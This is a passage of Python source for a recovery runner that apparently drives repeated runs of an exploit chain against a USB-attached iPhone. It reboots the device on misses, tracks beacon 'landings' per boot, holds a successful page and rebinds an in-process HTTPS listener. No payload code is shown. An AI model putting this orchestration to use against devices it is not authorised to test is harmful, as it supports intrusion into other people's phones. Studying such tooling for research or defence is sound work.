                "reroll_attempted": 0}

    def _geometry_save(self, stats):
        try:
            path = self._geometry_stats_path()
            os.makedirs(os.path.dirname(path), exist_ok=True)
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(stats, fh, sort_keys=True)
            os.replace(tmp, path)
        except OSError:
            pass

    def _geometry_stats(self):
        if self._geo_stats is not None:
            return self._geo_stats
        path = self._geometry_stats_path()
        stats = None
        try:
            with open(path, "r", encoding="utf-8") as fh:
                stats = json.load(fh)
        except (OSError, ValueError):
            stats = None
        if not isinstance(stats, dict) or not isinstance(stats.get("boots"),
                                                        dict):
            stats = {"boots": {}}
            # Seed once from the existing pass/beacon logs so a long-running
            # bad boot does not get a fresh 12-roll grace period on restart.
            boot_windows, boot_hold = [], {}
            passes_path = os.path.join(
                self.state_dir, "recovery-passes.jsonl")
            try:
                with open(passes_path, "r", encoding="utf-8") as fh:
                    for line in fh:
                        try:
                            r = json.loads(line)
                        except ValueError:
                            continue
                        boot = r.get("boot")
                        if not boot:
                            continue
                        start = r.get("epoch")
                        if start is None:
                            start = _ts_epoch(r.get("started_at") or "")
                        try:
                            start = float(start)
                        except (TypeError, ValueError):
                            start = None
                        boot_windows.append((start, boot))
                        if r.get("verdict") == "HOLD_OK":
                            boot_hold[boot] = boot_hold.get(boot, 0) + 1
            except OSError:
                pass
            boot_windows.sort(key=lambda x: (x[0] is None, x[0] or 0))
            try:
                import pwn_preflight as _pf
                with open(os.path.join(self.data, "beacons.log"), "r",
                          encoding="utf-8", errors="replace") as fh:
                    for line in fh:
                        ev = _pf.parse_beacon_line(line)
                        if not ev or ev.get("stage") != "D":
                            continue
                        ts = _ts_epoch(ev.get("ts") or "")
                        boot = None
                        if ts is not None:
                            for start, b in boot_windows:
                                if start is not None and start <= ts:
                                    boot = b
                        if not boot:
                            continue
                        p = ev.get("payload") or {}
                        cls = self._geometry_class(p.get("D"), p.get("A"))
                        if not cls:
                            continue
                        b = stats["boots"].setdefault(boot, self._geo_boot())
                        b["landings"] += 1
                        b[cls] = b.get(cls, 0) + 1
            except OSError:
                pass
            for boot, n in boot_hold.items():
                b = stats["boots"].setdefault(boot, self._geo_boot())
                b["hold_ok"] = max(b.get("hold_ok", 0), n)
            self._geometry_save(stats)
        for b in stats["boots"].values():
            for k, v in self._geo_boot().items():
                b.setdefault(k, v)
        self._geo_stats = stats
        return stats

    def _record_landing(self, rec):
        d = rec.get("D") or ""
        if not d:
            return
        boot = rec.get("boot") or self.locked_boot or ""
        if not boot:
            return
        stats = self._geometry_stats()
        b = stats["boots"].setdefault(boot, self._geo_boot())
        cls = self._geometry_class(d, rec.get("D_A"))
        if not cls:
            return
        b["landings"] = b.get("landings", 0) + 1
        b[cls] = b.get(cls, 0) + 1
        if rec.get("verdict") == "HOLD_OK":
            b["hold_ok"] += 1
        b["last_pass"] = rec.get("pass")
        b["last_verdict"] = rec.get("verdict") or ""
        b["updated_at"] = time.strftime("%Y-%m-%dT%H:%M:%SZ",
                                        time.gmtime(self.now()))
        self._geometry_save(stats)

    def _write_good_lock(self, boot, draw, evidence):
        """Record full-chain GOOD boot evidence."""
        import pwn_reroll as rr
        if not boot:
            return
        ev = [str(e) for e in (evidence or []) if e]
        try:
            rr.BootLock(rr.lock_path(self.cfg)).write(
                session=boot, draw=draw or "", evidence=ev, mode="good")
            self.lock_state = rr.boot_lock_state(self.cfg, boot)
        except Exception:
            pass

    async def _reroll_device(self, reason):
        """One iPhone-only reboot + crash backup + wait + rebind."""
        import pwn_reroll as rr
        reroll_fn = self.deps.get("reroll_fn")
        if reroll_fn is None:
            reroll_fn = rr.reroll_once
        r = None
        try:
            try:
                r = await reroll_fn(self.cfg, self.sink,
                                    bk=self._bk_get(), unlock=False)
            except TypeError:
                r = await reroll_fn()
        except Exception as exc:
            r = {"ok": False, "reason": repr(exc)[:160]}
        if not isinstance(r, dict):
            r = {"ok": bool(r)}
        if not r.get("ok"):
            self._log("ERR", "BOOT-REROLL failed (%s): %s"
                      % (reason, r.get("reason") or "?"))
            return r
        self._log("BOOT", "BOOT-REROLL ok (%s): %s -> %s"
                  % (reason, r.get("old") or "?", r.get("new") or "?"))
        if r.get("new"):
            self.locked_boot = str(r.get("new"))
        rebind_fn = self.deps.get("rebind_fn")
        if callable(rebind_fn):
            new_base = ""
            try:
                new_base = await rebind_fn()
            except Exception as exc:
                self._log("WARN", "BOOT-REROLL rebind failed: %r" % (exc,))
            if new_base:
                new_base = str(new_base).strip().rstrip("/")
                old_base = self.attach_base
                self.attach_base = new_base
                parsed = parse_attach_base(new_base) or {}
                public_host = str(
                    getattr(self.cfg, "public_host", "") or "").strip()
                expected = str(
                    public_host
                    or _ropt(self.opts, "attach_expected_host", "") or
                    parsed.get("host") or "").strip().lower().rstrip(".")
                self.attach_expected_host = expected
                self.attach_derived = bool(_ropt(
                    self.opts, "attach_derived", bool(public_host)))
                self.attach_explicit = False
                for key, val in (
                        ("attach_base", new_base),
                        ("attach_expected_host", self.attach_expected_host),
                        ("attach_derived", self.attach_derived),
                        ("attach_explicit", False)):
                    try:
                        setattr(self.opts, key, val)
                    except Exception:
                        pass
                self._log("SERVER", "REBIND attach_base %s -> %s after "
                          "boot reroll" % (old_base or "?", new_base))
                host = parsed.get("host", "")
                if not host.startswith("169.254."):
                    self._log("WARN", "BOOT-REROLL rebind origin %s is not "
                              "USB link-local" % new_base)
        self.lock_state = rr.boot_lock_state(self.cfg,
                                             self.locked_boot or "")
        return r

    async def _reboot_after_misses(self, rec):
        """N consecutive full-chain draw misses -> reboot iPhone (unbounded).

        No probeD in recovery: the full chain is the test.  The GOOD lock is
        degraded first so reroll_once's good-boot guard cannot block the
        deliberate reboot; held pages are still never touched.
        """
        import pwn_reroll as rr
        self.consecutive_boot_misses = 0
        if hold_read_marker(self.data) or self.holding:
            return EXIT_ERROR
        boot0 = await self._boot_id()
        if not boot0:
            self._log("WARN", "BOOT-REROLL skipped: boot unreadable")
            return None
        if self.locked_boot and boot0 != self.locked_boot:
            self._log("WARN", "BOOT-REROLL BOOT-MISMATCH %s -> %s"
                      % (self.locked_boot, boot0))
            return EXIT_BOOT_MISMATCH
        if not bool(_ropt(self.opts, "reroll", True)):
            self._log("WARN", "BOOT-REROLL boot=%s: --no-reroll, not rebooting"
                      % boot0)
            return EXIT_BOOT_GATE_STOP
        if (self.max_boot_reboots > 0
                and self.boot_reboots >= self.max_boot_reboots):
            self._log("WARN", "BOOT-REROLL boot=%s: reboot budget exhausted "
                      "(%d/%d) -- stopping"
                      % (boot0, self.boot_reboots, self.max_boot_reboots))
            return EXIT_BOOT_GATE_STOP
        lock_now = rr.boot_lock_state(self.cfg, boot0)
        if lock_now.get("state") == "locked-good":
            rr.BootLock(rr.lock_path(self.cfg)).invalidate(
                session=boot0,
                draw=(lock_now.get("lock") or {}).get("draw") or "",
                evidence=(lock_now.get("lock") or {}).get("evidence") or [],
                reason="%d consecutive full-chain draw misses"
                       % self.boot_miss_probe_after)
            self.lock_state = rr.boot_lock_state(self.cfg, boot0)
        self._log("BOOT", "BOOT-REROLL after %d consecutive full-chain draw "
                  "misses boot=%s last=%s"
                  % (self.boot_miss_probe_after, boot0,
                     rec.get("verdict") or "?"))
        r = await self._reroll_device("%d full-chain draw misses"
                                      % self.boot_miss_probe_after)
        if not r or not r.get("ok"):
            return EXIT_BOOT_GATE_STOP
        self.boot_reboots += 1
        self._log("BOOT", "BOOT-REROLL ok count=%d%s: %s -> %s"
                  % (self.boot_reboots,
                     ("/%d" % self.max_boot_reboots)
                     if self.max_boot_reboots > 0 else "/unbounded",
                     r.get("old") or "?", r.get("new") or "?"))
        return "continue"

    async def _note_full_chain_outcome(self, rec):
        """Track full-chain misses; reboot iPhone on threshold."""
        verdict = str(rec.get("verdict") or "")
        boot = str(rec.get("boot") or self.locked_boot or "")
        d = rec.get("D") or ""
        d_a = rec.get("D_A") or ""
        geo_cls = self._geometry_class(d, d_a) if d else None
        if verdict == "HOLD_OK" or geo_cls == "normal":
            self.consecutive_boot_misses = 0
            if boot:
                self.locked_boot = boot
                self._write_good_lock(
                    boot, d,
                    ["pass-%s@%s" % (rec.get("pass"),
                                     rec.get("started_at") or "")])
            return None
        if verdict not in DRAW_MISS_VERDICTS:
            return None
        self.consecutive_boot_misses += 1
        self._log("BOOT", "FULL-CHAIN miss %d/%d verdict=%s boot=%s"
                  % (self.consecutive_boot_misses,
                     self.boot_miss_probe_after, verdict, boot or "?"))
        if (self.boot_miss_probe_after <= 0
                or self.consecutive_boot_misses < self.boot_miss_probe_after):
            return None
        return await self._reboot_after_misses(rec)

    async def _geometry_reroll(self, rec):
        """User-approved rule: a GOOD-locked boot with N full-roll landings,
        zero normal D>A and zero HOLD_OK is geometry-degraded; invalidate the
        lock and re-enter the boot gate for an iPhone-only reroll.  Never
        reboots the host, never acts on a hold marker/held page."""
        import pwn_reroll as rr
        if rec.get("verdict") == "HOLD_OK" or not rec.get("D"):
            return None
        threshold = int(_ropt(self.opts, "geometry_reroll_after", 12) or 0)
        if threshold <= 0 or not bool(_ropt(self.opts, "reroll", True)):
            return None
        if hold_read_marker(self.data) or self.holding:
            return None
        boot = rec.get("boot") or self.locked_boot or ""
        if not boot:
            return None
        stats = self._geometry_stats()
        b = stats["boots"].setdefault(boot, self._geo_boot())
        if (b.get("landings", 0) < threshold or b.get("normal", 0) > 0
                or b.get("hold_ok", 0) > 0 or b.get("reroll_attempted", 0)):
            return None
        lock_now = rr.boot_lock_state(self.cfg, boot)
        if not lock_now.get("matched") or lock_now.get("state") != "locked-good":
            return None
        ok = rr.BootLock(rr.lock_path(self.cfg)).invalidate(
            session=boot, draw=(lock_now.get("lock") or {}).get("draw") or "",
            evidence=(lock_now.get("lock") or {}).get("evidence") or [],
            reason="geometry-degraded: %d full-roll landings, zero normal/HOLD_OK"
                   % b.get("landings", 0))
        lock_after = rr.boot_lock_state(self.cfg, boot)
        if (not ok or lock_after.get("state") != "degraded"
                or lock_after.get("blocked")):
            self._log("ERR", "BOOT-GEOMETRY-DEGRADED lock invalidation "
                      "failed (ok=%s state=%s) -- not rerolling"
                      % (ok, lock_after.get("state")))
            return None
        b["reroll_attempted"] = 1
        b["reroll_at"] = time.strftime("%Y-%m-%dT%H:%M:%SZ",
                                       time.gmtime(self.now()))
        self._geometry_save(stats)
        self._log("BOOT", "BOOT-GEOMETRY-DEGRADED boot=%s landings=%d "
                  "normal=0 hold_ok=0 -> iPhone-only reroll via boot gate"
                  % (boot, b.get("landings", 0)))
        self._write_state(self._state_doc(
            "BOOT_GEOMETRY_DEGRADED", "BOOT_GEOMETRY_DEGRADED",
            exit_code=None, **_rec_extra(rec)))
        # Force exactly one iPhone-only reboot now.  Re-entering the boot
        # gate alone is not enough: probeD can be GOOD on this same boot (the
        # whole premise of the rule), and run_gate only rerolls on BAD-DRAW.
        reroll_fn = self.deps.get("reroll_fn")
        if reroll_fn is None:
            reroll_fn = rr.reroll_once
        r = None
        try:
            try:
                r = await reroll_fn(self.cfg, self.sink,
                                    bk=self._bk_get(), unlock=False)
            except TypeError:
                r = await reroll_fn()
        except Exception as exc:
            r = {"ok": False, "reason": repr(exc)[:160]}
        if not isinstance(r, dict):
            r = {"ok": bool(r)}
        if not r.get("ok"):
            self._log("ERR", "BOOT-GEOMETRY-DEGRADED iPhone reroll "
                      "failed: %s (will not retry-loop this boot)"
                      % (r.get("reason") or "?"))
            return None
        self._log("BOOT", "BOOT-GEOMETRY-DEGRADED iPhone reroll ok: "
                  "%s -> %s" % (r.get("old") or "?",
                                r.get("new") or "?"))
        if r.get("new"):
            self.locked_boot = str(r.get("new"))
        rebind_fn = self.deps.get("rebind_fn")
        if callable(rebind_fn):
            # _rebind already waits up to 180s for USB 169.254; await it once
            # and apply the full attach metadata (same fields as _boot_gate).
            new_base = ""
            try:
                new_base = await rebind_fn()
            except Exception as exc:
                self._log("WARN", "BOOT-GEOMETRY-DEGRADED rebind "
                          "failed: %r" % (exc,))
            if new_base:
                new_base = str(new_base).strip().rstrip("/")
                old_base = self.attach_base
                self.attach_base = new_base
                parsed = parse_attach_base(new_base) or {}
                public_host = str(
                    getattr(self.cfg, "public_host", "") or "").strip()
                expected = str(
                    public_host
                    or _ropt(self.opts, "attach_expected_host", "") or
                    parsed.get("host") or "").strip().lower().rstrip(".")
                self.attach_expected_host = expected
                self.attach_derived = bool(_ropt(
                    self.opts, "attach_derived", bool(public_host)))
                self.attach_explicit = False
                for key, val in (
                        ("attach_base", new_base),
                        ("attach_expected_host", self.attach_expected_host),
                        ("attach_derived", self.attach_derived),
                        ("attach_explicit", False)):
                    try:
                        setattr(self.opts, key, val)
                    except Exception:
                        pass
                self._log("SERVER", "REBIND attach_base %s -> %s after "
                          "geometry reroll" % (old_base or "?", new_base))
                host = parsed.get("host", "")
                if not host.startswith("169.254."):
                    self._log("WARN", "BOOT-GEOMETRY-DEGRADED rebind "
                              "origin %s is not USB link-local"
                              % new_base)
        gate_code = await self._boot_gate()
        if gate_code is None:
            self._log("BOOT", "BOOT-GEOMETRY-DEGRADED recovered: full chain "
                      "continues boot=%s" % (self.locked_boot or "?"))
            return "continue"
        verdict = ("BOOT_MISMATCH" if gate_code == EXIT_BOOT_MISMATCH
                   else ("HOLD_MARKER" if gate_code == EXIT_ERROR
                         else "BOOT_GATE_STOP"))
        self._write_state(self._state_doc(
            verdict, verdict, exit_code=gate_code, boot=self.locked_boot))
        return gate_code

    def _derived_listener_error(self, health):
        """Fail-closed check that /status serves OUR derived boringfail host."""
        listener = health.get("listener") if isinstance(health, dict) else None
        expected = self.attach_expected_host
        if not isinstance(listener, dict):
            detail = ("server /status has no listener telemetry (legacy "
                      "server?)")
        else:
            tls_mode = str(listener.get("tls_mode") or "").strip().lower()
            public_host = str(listener.get("public_host") or "").strip() \
                .lower().rstrip(".")
            if tls_mode == "boringfail" and expected and public_host == expected:
                return ""
            detail = ("listener.tls_mode=%r listener.public_host=%r"
                      % (listener.get("tls_mode"),
                         listener.get("public_host")))
        parsed = parse_attach_base(self.attach_base) or {}
        host = parsed.get("host") or expected or "<banner host>"
        port = parsed.get("port") or 8443
        return (
            "ATTACH MISMATCH: running server TLS host/mode differs from "
            "current USB link-local derived %s (expected boringfail host %s; "
            "%s). Use --attach-server https://%s:%s (banner host) as explicit "
            "override or restart the persistent server explicitly so "
            "boringfail uses this link-local host; never silently falling "
            "back to air.local."
            % (self.attach_base, expected or "<none>", detail, host, port))

    async def run(self):
        if bool(_ropt(self.opts, "verify_only", False)):
            return self._verify_only()
        health_fn = self.deps.get("health_fn") or check_attach_health
        if not self.attach_base:
            if self.attach_derived and self.attach_derive_error:
                msg = ("unable to derive boringfail attach origin from local "
                       "USB IPv4 (%s); pass --attach-server https://<banner "
                       "host>:<port> explicitly (never spawns a competing "
                       "listener)" % self.attach_derive_error)
            else:
                msg = ("recover requires --attach-server/W18_BASE_URL "
                       "(auto-derive unavailable; never spawns a competing "
                       "listener)")
            self._log("ERR", msg)
            self._write_state(self._state_doc(
                "ERROR", "NO_ATTACH_BASE", exit_code=EXIT_ERROR))
            return EXIT_ERROR
        skip_health = bool(_ropt(self.opts, "skip_health", False))
        if skip_health and not self.attach_derived:
            health = {"ok": True, "skipped": True}
        else:
            health = health_fn(self.attach_base)
        if not isinstance(health, dict):
            health = {"ok": bool(health)}
        if not health.get("ok"):
            self._log("ERR", "LISTENER_DOWN %s %s"
                      % (self.attach_base, health.get("error", "")))
            if not bool(_ropt(self.opts, "dry_run", False)):
                self._write_state(self._state_doc(
                    "LISTENER_DOWN", "LISTENER_DOWN", exit_code=2,
                    health=health))
            return EXIT_LISTENER_DOWN
        if self.attach_derived:
            err = self._derived_listener_error(health)
            if err:
                self._log("ERR", err)
                if not bool(_ropt(self.opts, "dry_run", False)):
                    self._write_state(self._state_doc(
                        "ATTACH_MISMATCH", "ATTACH_MISMATCH",
                        exit_code=EXIT_ERROR, health=health))
                return EXIT_ERROR
        clear_hold = bool(_ropt(self.opts, "clear_hold", False))
        if bool(_ropt(self.opts, "dry_run", False)):
            if clear_hold:
                self._log("WARN", "RECOVER dry-run: --clear-hold ignored "
                          "(dry-run is read-only); hold marker NOT removed -- "
                          "re-run without --dry-run after operator approval")
            import pwn_reroll as rr
            boot = await self._boot_id() if self.deps.get("boot_id_fn") \
                else ""
            lock = rr.boot_lock_state(self.cfg, boot)
            info = {
                "dry_run": True, "attach_server": self.attach_base,
                "health": health, "lock": lock,
                "marker": hold_read_marker(self.data),
                "state": os.path.join(self.state_dir, RECOVERY_STATE_NAME),
            }
            if bool(_ropt(self.opts, "json", False)):
                print(json.dumps(info, sort_keys=True))
            else:
                print("RECOVER dry-run attach=%s health=%s lock=%s"
                      % (self.attach_base, health.get("ok"),
                         lock.get("state")))
            return EXIT_OK
        marker = hold_read_marker(self.data)
        if marker:
            rec = await self._marker_reconcile(marker)
            if rec.get("action") == "release":
                hold_remove_marker(self.data)
                self._log("WARN", "STALE-HOLD-MARKER auto-released "
                          "epoch=%s reason=%s (strong death evidence; no "
                          "page/kill action)"
                          % (marker.get("epoch"), rec.get("reason")))
                marker = None
        if marker and not clear_hold:
            self._log("ERR", "REFUSING live recover: valid hold marker exists; "
                      "use --dry-run/--verify-only, or %s" % HOLD_CLEAR_HINT)
            return EXIT_ERROR
        import pwn_supervisor as sup
        lease = self.deps.get("lease") or sup.LaneLease(
            self.state_dir, getattr(self.cfg, "udid", "") or "nodevice")
        if not lease.acquire():
            self._log("WARN", "BUSY %s" % getattr(lease, "note", ""))
            self._write_state(self._state_doc(
                "BUSY", "BUSY", exit_code=EXIT_BUSY))
            return EXIT_BUSY
        try:
            marker = hold_read_marker(self.data)
            if marker:
                rec_m = await self._marker_reconcile(marker)
                if rec_m.get("action") == "release":
                    hold_remove_marker(self.data)
                    self._log("WARN", "STALE-HOLD-MARKER auto-released "
                              "epoch=%s reason=%s"
                              % (marker.get("epoch"), rec_m.get("reason")))
                    marker = None
                elif clear_hold:
                    mepoch = marker.get("epoch")
                    hold_remove_marker(self.data)
                    self._log("WARN", "HOLD-MARKER cleared explicitly with "
                              "--clear-hold after operator approval "
                              "epoch=%s (json+txt removed; continuing live "
                              "recovery; auto-default)"
                              % (mepoch if mepoch is not None else "?"))
                    marker = None
            if marker or self.holding:
                why = ("valid hold marker" if marker else "held page")
                hint = ("; %s" % HOLD_CLEAR_HINT) if marker else ""
                self._log("ERR", "REFUSING live recover: %s exists; "
                          "never probe/reload a held page%s" % (why, hint))
                self._write_state(self._state_doc(
                    "ERROR", "HOLD_MARKER", exit_code=EXIT_ERROR))
                return EXIT_ERROR
            hold_remove_marker(self.data)
            import pwn_reroll as rr
            if bool(_ropt(self.opts, "forget_lock", False)):
                rr.BootLock(rr.lock_path(self.cfg)).forget()
                self._log("BOOT", "boot lock forgotten (explicit flag)")
            self._geometry_stats()   # seed/load per-boot landing stats once
            gate_code = await self._boot_gate()
            if gate_code is not None:
                if gate_code == EXIT_BOOT_MISMATCH:
                    verdict = "BOOT_MISMATCH"
                elif gate_code == EXIT_ERROR:
                    verdict = "HOLD_MARKER"
                else:
                    verdict = "BOOT_GATE_STOP"
                self._write_state(self._state_doc(
                    verdict, verdict, exit_code=gate_code,
                    boot=self.locked_boot))
                return gate_code
            last = None
            pass_no = 0
            while True:
                pass_no += 1
                if self.max_passes > 0 and pass_no > self.max_passes:
                    break
                marker_now = hold_read_marker(self.data)
                if marker_now:
                    self._log("ERR", "REFUSING next pass: valid hold marker "
                              "exists -- no probe/reload of a held page; %s"
                              % HOLD_CLEAR_HINT)
                    self.last_verdict = "HOLD_MARKER"
                    self._write_state(self._state_doc(
                        "ERROR", "HOLD_MARKER", exit_code=EXIT_ERROR,
                        boot=self.locked_boot))
                    return EXIT_ERROR
                rec = await self._run_pass(pass_no, health)
                last = rec
                self.pass_records.append(rec)
                self._append_pass(rec)
                self._record_landing(rec)
                out = await self._note_full_chain_outcome(rec)
                if out == "continue":
                    if pass_no > 0:
                        pass_no -= 1
                    continue
                if isinstance(out, int):
                    verdict = ("BOOT_MISMATCH" if out == EXIT_BOOT_MISMATCH
                               else ("HOLD_MARKER" if out == EXIT_ERROR
                                     else "BOOT_GATE_STOP"))
                    self._write_state(self._state_doc(
                        verdict, verdict, exit_code=out,
                        boot=self.locked_boot, **_rec_extra(rec)))
                    return out
                if rec["verdict"] == "HOLD_OK":
                    proof = rec.get("proof") or {}
                    marker_ok = hold_write_marker(
                        self.data, proof, url=rec.get("url") or "",
                        boot=rec.get("boot") or self.locked_boot,
                        session=(self.lock_state.get("lock") or {}).get(
                            "session", ""),
                        epoch=(rec.get("fq_epoch") or rec.get("epoch")),
                        verified=bool(rec.get("verified_fq")))
                    if not marker_ok:
                        self.last_verdict = "PROOF_FAIL"
                        self._write_state(self._state_doc(
                            "PROOF_FAIL", "PROOF_FAIL", exit_code=10,
                            **_rec_extra(rec)))
                        return EXIT_PROOF_FAIL
                    self.last_verdict = "HOLD_OK"
                    self._write_state(self._state_doc(
                        "HOLD_OK", "HOLD_OK", exit_code=0, proof=proof,
                        url=rec.get("url"),
                        boot=rec.get("boot"),
                        **_rec_extra(rec, ("proof", "url", "boot"))))
                    if bool(_ropt(self.opts, "once", False)):
                        if self.hold_after_ok:
                            self._log(
                                "RECOVER", "--once: one recovery pass only; "
                                "integrated listener keeps serving the held "
                                "page until Ctrl-C/loss (no auto-recovery "
                                "after hold loss)")
                        else:
                            self._log(
                                "RECOVER", "--once: exiting after HOLD_OK "
                                "(single pass; no auto-recovering hold; "
                                "rerun without --once for continuous hold)")
                    if self.hold_after_ok:
                        lost = await self._hold_live(rec)
                        if lost:
                            if (self.max_passes > 0
                                    and pass_no >= self.max_passes):
                                self.last_verdict = "HOLD_LOST"
                                self._write_state(self._state_doc(
                                    "HOLD_LOST", "HOLD_LOST",
                                    exit_code=EXIT_RETRIES_EXHAUSTED,
                                    url=rec.get("url"),
                                    boot=rec.get("boot"),
                                    **_rec_extra(rec, ("proof",
                                                       "url", "boot"))))
                                return EXIT_RETRIES_EXHAUSTED
                            if self.backoff_s > 0:
                                await self.sleep(self.backoff_s)
                            continue
                    return EXIT_OK
                if rec["verdict"] != "HOLD_OK":
                    geo = await self._geometry_reroll(rec)
                    if geo == "continue":
                        # Recovery after a forced reroll is not a consumed
                        # pass; keep --once/--max-passes from exiting early.
                        if pass_no > 0:
                            pass_no -= 1
                        continue
                    if geo is not None:
                        return geo
                if rec["verdict"] in ("BOOT_MISMATCH", "PROOF_FAIL"):
                    code = VERDICT_EXIT.get(rec["verdict"], EXIT_ERROR)
                    self.last_verdict = rec["verdict"]
                    self._write_state(self._state_doc(
                        rec["verdict"], rec["verdict"], exit_code=code,
                        **_rec_extra(rec)))
                    return code
                self._write_state(self._state_doc(
                    rec["verdict"], rec["verdict"], exit_code=None,
                    **_rec_extra(rec)))
                if ((self.max_passes <= 0 or pass_no < self.max_passes)
                        and self.backoff_s > 0):
                    await self.sleep(self.backoff_s)
            code = EXIT_RETRIES_EXHAUSTED
            self._write_state(self._state_doc(
                "RETRIES_EXHAUSTED",
                (last or {}).get("verdict", "RETRIES_EXHAUSTED"),
                exit_code=code, **_rec_extra(last)))
            return code
        finally:
            lease.release()

    def _verify_only(self):
        data = self.data
        proof = hold_verify(
            data, eval_sock=_ropt(self.opts, "eval_sock", None),
            require_eval=bool(_ropt(self.opts, "require_eval", False)),
            now=self.now())
        if bool(_ropt(self.opts, "json", False)):
            print(json.dumps(proof, sort_keys=True))
        else:
            print("RECOVER verify-only ok=%s level=%s missing=%s"
                  % (proof.get("ok"), proof.get("verified_level"),
                     ",".join(proof.get("missing") or []) or "-"))
        return 0 if proof.get("ok") else 1


def _recover_pid_path(cfg):
    return os.path.join(cfg.state, "pwn.pid")


def _write_recover_pid(cfg):
    path = _recover_pid_path(cfg)
    try:
        try:
            with open(path, "r", encoding="utf-8") as fh:
                old = int(fh.read().strip() or 0)
        except (OSError, ValueError):
            old = 0
        if old > 0 and old != os.getpid():
            try:
                os.kill(old, 0)
                return None          # never clobber another live pwn pid
            except OSError:
                pass
        os.makedirs(cfg.state, exist_ok=True)
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            fh.write("%d\n" % os.getpid())
        os.replace(tmp, path)
        return path
    except OSError:
        return None


def _remove_recover_pid(cfg, path=None):
    if not path:
        return
    try:
        with open(path, "r", encoding="utf-8") as fh:
            pid = int(fh.read().strip() or 0)
        if pid == os.getpid():
            os.unlink(path)
    except (OSError, ValueError):
        pass


def _integrated_origin(cfg, server_mod):
    scheme = "http" if getattr(cfg, "http", False) else "https"
    host = str(getattr(cfg, "public_host", None)
               or getattr(cfg, "ip", "") or "").strip()
    if not host:
        try:
            host = str(server_mod.local_ipv4s()[0])
        except Exception:
            host = "127.0.0.1"
    return "%s://%s:%d" % (scheme, host, int(cfg.port))


def _sync_integrated_server(cfg, server_mod):
    """Bind server.py's import-time runtime globals to this Config.

    pwn_cli imports pwn_preflight (and therefore server.py) while building the
    recover parser, before Config canonicalises W18_DATA/W18_PORT.  The
    integrated listener must nevertheless serve THIS Config's data tree, port
    and cert paths, exactly as a fresh `import server` after Config would.
    """
    data = os.path.abspath(getattr(cfg, "data", "") or "")
    if data:
        server_mod.DATA = data
        server_mod.LOG = os.path.join(data, "beacons.log")
        server_mod.DECODED = os.path.join(data, "beacons-decoded.log")
        server_mod.EVENTS = os.path.join(data, "w18-events.jsonl")
        server_mod.CERT = os.path.abspath(
            os.environ.get("W18_CERT")
            or os.path.join(data, "server.pem"))
        server_mod.KEY = os.path.abspath(
            os.environ.get("W18_KEY")
            or os.path.join(data, "server.key"))
        server_mod.CERT_PINNED = bool(
            os.environ.get("W18_CERT") or os.environ.get("W18_KEY"))
        cache = getattr(server_mod, "_EV_CACHE", None)
        if isinstance(cache, dict):
            cache.clear()
            cache.update({"stamp": None, "rows": []})
    root = os.path.abspath(os.environ.get("W18_ROOT")
                           or getattr(cfg, "root", "") or "")
    if root:
        server_mod.ROOT = root
    try:
        server_mod.PORT = int(cfg.port)
    except (TypeError, ValueError):
        pass


def _cmd_recover_integrated(fg, cfg, sink, opts, ns):
    """Self-contained recover: one process owns the listener and state machine.

    The HTTPS/boringfail server runs as a daemon thread in THIS process via
    `pwn_foreground.serve_in_thread` (single listener, normal Config port and
    TLS/public_host behavior).  Recovery then talks to that in-process origin;
    explicit --attach-server/W18_BASE_URL never reaches here.
    """
    import server as srv
    cfg.server = srv
    _sync_integrated_server(cfg, srv)
    try:
        cfg.ip = srv.local_ipv4s()[0]
    except Exception:
        cfg.ip = getattr(cfg, "ip", "") or ""
    handle = None
    pidfile = None
    try:
        try:
            handle = fg.serve_in_thread(cfg, sink, srv)
        except OSError as exc:
            sink.emit("ERR", "cannot listen on :%d (%s)%s"
                      % (cfg.port, getattr(exc, "strerror", None) or exc,
                         " -- busy: pass --port" if cfg.port_explicit else ""),
                      0)
            return EXIT_LISTENER_DOWN
        pidfile = _write_recover_pid(cfg)
        origin = _integrated_origin(cfg, srv)
        tls_mode = str(getattr(cfg, "tls_mode", "") or "").strip().lower()
        public_host = str(getattr(cfg, "public_host", "") or "").strip()
        opts.attach_base = origin
        opts.attach_explicit = False
        opts.attach_derive_error = ""
        if public_host:
            opts.attach_derived = True
            opts.attach_expected_host = public_host
        else:
            opts.attach_derived = False
            opts.attach_expected_host = ""
        opts.integrated = True
        opts.hold_after_ok = True
        try:
            opts.hold_for = max(0.0, float(ns.hold_for or 0.0))
        except (TypeError, ValueError):
            opts.hold_for = 0.0
        cfg.attach_server = origin
        cfg.base_url = origin
        sink.emit("SERVER", "integrated recover: in-process %s listener %s "
                  "(pid=%d, no external server/screen); Ctrl-C stops"
                  % (tls_mode or ("http" if cfg.http else "https"), origin,
                     os.getpid()), 0)
        runner = RecoveryRunner(cfg, sink, opts)

        async def _rebind():
            """Stop the old listener and rebind host/TLS on the new USB IP.

            Called after a successful device reboot/reroll: the iPhone's USB
            link-local address (and therefore the boringfail public_host/TLS
            leaf) changes, while the integrated process keeps one listener on
            the same port.  The old handle is stopped before the new bind;
            data/TLS cache and the embedded offline chain are reused.
            """
            nonlocal handle
            old_origin = _integrated_origin(cfg, srv)
            old_host = str(getattr(cfg, "public_host", "") or
                           getattr(cfg, "ip", "") or "").strip()
            old_handle = handle
            if old_handle is not None:
                stopper = getattr(old_handle, "stop", None)
                if callable(stopper):
                    try:
                        stopper()
                    except Exception as exc:
                        sink.emit("WARN", "REBIND stopping old listener "
                                  "failed: %r" % (exc,), 0)
            # stop() closes the socket and joins the thread; give a slow
            # teardown a brief window before binding the same port again.
            await asyncio.sleep(0.05)
            # After an iPhone reboot its USB link-local (169.254.x.x) interface
            # can take ~30s to come back.  If we rebind before it exists,
            # local_ipv4s() falls back to the LAN/Wi-Fi address and the
            # iPhone cannot reach the listener (NO_NAV).  Wait briefly for a
            # USB link-local before choosing/binding the new origin.
            wait_until = time.time() + 180.0
            while True:
                try:
                    cur_ips = srv.local_ipv4s()
                except Exception:
                    cur_ips = []
                if any(str(ip).startswith("169.254.") for ip in cur_ips):
                    break
                if time.time() >= wait_until:
                    sink.emit("WARN", "REBIND: no USB 169.254 IPv4 after "
                              "180s; using %s" % (cur_ips[0] if cur_ips
                                                  else "?"), 0)
                    break
                await asyncio.sleep(2.0)
            try:
                cfg.ip = srv.local_ipv4s()[0]
            except Exception:
                cfg.ip = getattr(cfg, "ip", "") or ""
            new_handle = None
            last_exc = None
            for attempt in range(20):
                try:
                    new_handle = fg.serve_in_thread(cfg, sink, srv)
                    break
                except OSError as exc:
                    last_exc = exc
                    if (getattr(exc, "errno", None) not in (48, 98, 10048)
                            or attempt == 19):
                        raise
                    await asyncio.sleep(0.05)
